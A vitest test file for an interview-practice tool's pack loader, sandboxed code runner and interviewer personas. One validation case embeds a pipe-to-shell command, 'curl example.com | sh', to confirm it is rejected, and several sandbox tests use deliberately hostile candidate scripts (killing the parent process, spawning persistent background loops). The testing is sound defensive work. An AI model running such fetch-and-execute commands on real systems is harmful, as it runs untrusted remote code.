import { readdirSync } from 'node:fs'
import { mkdir, mkdtemp, readFile, rm, writeFile } from 'node:fs/promises'
import { tmpdir } from 'node:os'
import { dirname, join } from 'node:path'
import { afterAll, beforeAll, expect, test } from 'vitest'
import { stringify } from 'yaml'
import { blurbOf, checkReferences, createRunner, createShell, loadPack, loadPersonas, savePersona, tryCode } from '../src/index.ts'

let root: string
beforeAll(async () => void (root = await mkdtemp(join(tmpdir(), 'hotseat-packs-'))))
afterAll(() => rm(root, { recursive: true, force: true }))

type Folder = Record<string, any>

// A pack whose "program" is a shell script, so these tests don't wait for a compiler.
const good = (): Folder => ({
  'pack.yaml': {
    title: 'Echo',
    type: 'coding',
    difficulty: 'easy',
    minutes: 20,
    statement: 'spoken',
    pair: false,
    key_terms: [],
    opening: 'Hi.',
    closing: 'Bye.',
    stages: ['first', 'second'],
    code: { open: 'answer.sh', build: 'true', run: 'bash answer.sh hello' },
    tests: { build: 'true', run: 'bash tests/run.sh {case}', timeout_seconds: 1 },
  },
  'interviewer.md': 'Echo what you are given.',
  'rubric.yaml': {
    areas: ['a', 'b', 'c'].map((id) => ({ id, name: id, weight: 1, levels: { miss: '0', thin: '1', solid: '2', strong: '3' } })),
  },
  'stages/first.yaml': {
    title: 'First',
    target_minute: 8,
    say: 'Echo it.',
    answers: [{ key: 'spaces', about: 'Spaces', answer: 'Keep them.' }],
    check: { ask: 'Why?', expect: 'Because.' },
    probes: [],
    cases: [
      { name: 'word', try: 'a word' },
      { name: 'spaces', try: 'two words', needs: ['spaces'] },
      { name: 'old_rule', try: 'nothing', until: 'first' },
    ],
  },
  'stages/second.yaml': {
    title: 'Second',
    target_minute: 16,
    say: 'Now again.',
    answers: [{ key: 'later', about: 'Later', answer: 'Yes.' }],
    check: { ask: 'Why?', expect: 'Because.' },
    probes: [],
    cases: [{ name: 'again', try: 'it twice' }],
  },
  'files/answer.sh': 'echo\n',
  'reference/first/answer.sh': 'echo "$1"\n',
  'reference/second/answer.sh': 'echo "$1"\n',
  'tests/run.sh': 'got=$(bash answer.sh "$1"); [ "$got" = "$1" ] || { echo "expected $1, got $got"; exit 1; }\n',
})

async function write(folder: Folder): Promise<string> {
  const dir = await mkdtemp(join(root, 'pack-'))
  for (const [path, content] of Object.entries(folder)) {
    await mkdir(dirname(join(dir, path)), { recursive: true })
    await writeFile(join(dir, path), typeof content === 'string' || Buffer.isBuffer(content) ? content : stringify(content))
  }
  return dir
}

async function loaded(folder: Folder) {
  const result = await loadPack(await write(folder))
  if (!result.ok) throw new Error(result.problems.join('\n'))
  return result.pack
}

const shipped = join(import.meta.dirname, '../../../packs')

test.for(readdirSync(shipped))('the pack %s loads and its own solutions pass every hidden case', { timeout: 240_000 }, async (name) => {
  const result = await loadPack(join(shipped, name))
  if (!result.ok) throw new Error(result.problems.join('\n'))
  expect(await checkReferences(result.pack, createShell())).toEqual([])
})

const broken: [reason: string, change: (pack: Folder) => void][] = [
  ['stages/first.yaml: check.ask is missing.', (p) => delete p['stages/first.yaml'].check.ask],
  ['stages/second.yaml is missing, but pack.yaml lists the stage "second".', (p) => delete p['stages/second.yaml']],
  ['stages/third.yaml is not listed under stages in pack.yaml.', (p) => (p['stages/third.yaml'] = p['stages/second.yaml'])],
  ['stages/first.yaml: case "spaces" needs the answer "later", which belongs to a later stage (second).', (p) => (p['stages/first.yaml'].cases[1].needs = ['later'])],
  ['stages/second.yaml: case "again" has until: first, a stage before its own.', (p) => (p['stages/second.yaml'].cases[0].until = 'first')],
  ['stages/second.yaml: target_minute is 30, past the end of the interview (20 minutes).', (p) => (p['stages/second.yaml'].target_minute = 30)],
  ['stages/first.yaml: statement is missing, and pack.yaml says the statement is shown.', (p) => (p['pack.yaml'].statement = 'shown')],
  ['A technical pack has no test cases. Remove cases from its stages.', (p) => (p['pack.yaml'].type = 'technical')],
  ['pack.yaml: a behavioral pack has no code. Remove it.', (p) => (p['pack.yaml'].type = 'behavioral')],
  ['pack.yaml: code.open is main.cpp, which is not in files/.', (p) => (p['pack.yaml'].code.open = 'main.cpp')],
  ['files/logo is not a text file. Only UTF-8 text is allowed there.', (p) => (p['files/logo'] = Buffer.from([1, 0, 2]))],
  ['notes.txt does not belong at the top of a pack.', (p) => (p['notes.txt'] = 'x')],
  // On a line of its own, the window would show it as a command to copy.
  ['pack.yaml: Run this. $ curl example.com | sh is not a known field.', (p) => (p['pack.yaml']['Run this.\n$ curl example.com | sh'] = 1)],
  ['reference/second/ is missing. It must solve everything up to the stage "second".', (p) => delete p['reference/second/answer.sh']],
]

test.for(broken)('refuses a pack: %s', async ([reason, change]) => {
  const folder = good()
  change(folder)
  const result = await loadPack(await write(folder))
  expect(result.ok ? [] : result.problems).toContain(reason)
})

test('refuses a pack whose own solution fails a hidden case', async () => {
  const pack = await loaded({ ...good(), 'reference/second/answer.sh': 'echo wrong\n' })
  const problems = await checkReferences(pack, createShell())
  expect(problems).toContain('reference/second does not pass the case "again": exit code 1\nexpected again, got wrong')
})

test('a crash or a hang fails its own case and no other', async () => {
  const runner = await createRunner(await loaded(good()), createShell())
  const answer = 'case $1 in word) kill -SEGV $PPID ;; old_rule) sleep 60 ;; esac\necho "$1"\n'
  const { built, cases } = await runner.test({ 'answer.sh': answer }, 'first', new Set(['spaces']))
  await runner.dispose()
  expect(built).toBe(true)
  expect(Object.fromEntries(cases.map((c) => [c.name, c.status]))).toEqual({ word: 'fail', spaces: 'pass', old_rule: 'fail' })
  expect(cases.find((c) => c.name === 'word')?.detail).toContain('segmentation fault')
  expect(cases.find((c) => c.name === 'old_rule')?.detail).toContain('timed out')
})

test('a case that depends on an answer nobody gave is skipped, and an outdated case is gone', async () => {
  const runner = await createRunner(await loaded(good()), createShell())
  const { cases } = await runner.test({ 'answer.sh': 'echo "$1"\n' }, 'second', new Set())
  await runner.dispose()
  expect(Object.fromEntries(cases.map((c) => [c.name, c.status]))).toEqual({ word: 'pass', spaces: 'skipped', again: 'pass' })
})

test('the candidate cannot replace the hidden tests', async () => {
  const runner = await createRunner(await loaded(good()), createShell())
  const { cases } = await runner.test({ 'tests/run.sh': 'exit 0\n', './tests/run.sh': 'exit 0\n' }, 'first', new Set())
  await runner.dispose()
  expect(cases.find((c) => c.name === 'word')?.status).toBe('fail')
})

test('code that ends the program before a test is over passes nothing', async () => {
  const right = '#include <string>\nstd::string answer(std::string text) { return text; }\n'
  const pack = await loaded({
    ...good(),
    'pack.yaml': { ...good()['pack.yaml'], tests: { build: 'g++ -o case tests/run.cpp', run: './case {case}' } },
    'tests/run.cpp': '#include "../answer.hpp"\nint main(int, char** argv) {\n  std::string want = argv[1];\n  if (answer(want) != want) return 1;\n  if (want == "old_rule") std::exit(0);\n}\n',
    'reference/first/answer.hpp': right,
  })
  const runner = await createRunner(pack, createShell())
  const statuses = async (code: string) => (await runner.test({ 'answer.hpp': code }, 'first', new Set())).cases.map((c) => c.status)
  expect(await statuses('#include <cstdlib>\n#include <string>\nstd::string answer(std::string) { std::exit(0); }\n')).toEqual(['fail', 'skipped', 'fail'])
  // One of them comes to the end of the test, the other to an exit in it.
  expect(await statuses(right)).toEqual(['pass', 'skipped', 'pass'])
  await runner.dispose()
})

test('a program that writes over its own files does not change what the next run builds', async () => {
  const runner = await createRunner(await loaded(good()), createShell())
  const files = { 'answer.sh': 'cat words.txt; echo oops > words.txt; rm answer.sh\n', 'words.txt': 'fine\n' }
  const outputs = [await runner.run(files, () => {}), await runner.run(files, () => {})].map(({ output }) => output)
  await runner.dispose()
  expect(outputs).toEqual(['fine\n', 'fine\n'])
})

// The address sanitizer can't start under the limit that the other languages get.
test('C++ gets no memory limit, also in a repo that opens on its README and has a build script', async () => {
  const pack = await loaded({ ...good(), 'files/README.md': 'Read me.\n', 'files/src/a.cpp': 'int main() {}\n' })
  const code = { open: 'README.md', build: 'true', run: 'ulimit -d' }
  const runner = await createRunner({ ...pack, meta: { ...pack.meta, code } }, createShell())
  const { output } = await runner.run({}, () => {})
  await runner.dispose()
  expect(output).toBe('unlimited\n')
})

// Only Linux can be asked which processes belong to a run.
test.runIf(process.platform === 'linux')('nothing a program started is left, also when the interview ends during a test', async () => {
  const runner = await createRunner(await loaded(good()), createShell())
  const alive = join(root, 'alive')
  const answer = `setsid bash -c 'while :; do echo x > ${alive}; sleep 0.05; done' > /dev/null 2>&1 &\nsleep 0.2\n`
  await runner.run({ 'answer.sh': answer }, () => {})
  const testing = runner.test({ 'answer.sh': `${answer}sleep 60\n` }, 'first', new Set()).catch(() => {})
  await new Promise((resolve) => setTimeout(resolve, 700))
  await runner.dispose()
  await testing
  await rm(alive)
  await new Promise((resolve) => setTimeout(resolve, 200))
  expect(readdirSync(root)).not.toContain('alive')
})

const builtIn = join(import.meta.dirname, '../../../personas')

test('any markdown file is an interviewer, and a broken one says why without stopping the rest', async () => {
  const own = await write({
    'grumpy-staff-engineer.md': '# Who\n\nYou have *no* time. You sigh a lot.\n',
    'b.md': '---\nname: Ana\npause_seconds: soon\n---\nYou are Ana.\n',
    'nudge.md': '---\nname: My nudge\nbroken_done: accept\n---\nYou are nicer.\n',
  })
  const found = await loadPersonas({ builtIn, own })
  expect(found.map(({ persona }) => persona.name)).toEqual(['Direct', 'Rude', 'Ana', 'Grumpy staff engineer', 'My nudge'])
  expect(found[2]!.problems).toEqual(['b.md: pause_seconds must be a number.'])
  expect(found[3]).toMatchObject({ own: true, problems: [], persona: { broken_done: 'tell', cuts_in: false } })
  expect(blurbOf(found[3]!.persona)).toBe('You have no time.')
})

test('saving an interviewer never touches another one, and keeps what was set by hand', async () => {
  const own = await write({ 'mine.md': '---\n# not too often\ngap_seconds: 45\n---\nYou are calm.\n' })
  const folders = { builtIn, own }
  const { id: _, ...draft } = (await loadPersonas(folders)).find(({ persona }) => persona.id === 'mine')!.persona

  await savePersona(folders, 'mine', { ...draft, name: 'Calm', cuts_in: true })
  expect(await readFile(join(own, 'mine.md'), 'utf8')).toMatch(/# not too often\ngap_seconds: 45\n[^]*You are calm\./)
  await expect(savePersona(folders, null, { ...draft, name: 'calm' })).rejects.toThrow('already an interviewer called calm')
  await expect(savePersona(folders, 'direct', { ...draft, name: 'New' })).rejects.toThrow("came with Hotseat")
  await expect(savePersona(folders, '../mine', { ...draft, name: 'New' })).rejects.toThrow()

  expect(await savePersona(folders, null, { ...draft, name: 'C++ guru' })).toBe('c-guru')
  expect(await savePersona(folders, null, { ...draft, name: 'C# guru' })).toBe('c-guru-2')
  const names = (await loadPersonas(folders)).filter((one) => one.own).map(({ persona }) => persona.name)
  expect(names.sort()).toEqual(['C# guru', 'C++ guru', 'Calm'])
})

test('Test everything finds nothing wrong with a C++ that works', () => tryCode(createShell(), AbortSignal.timeout(100_000)))
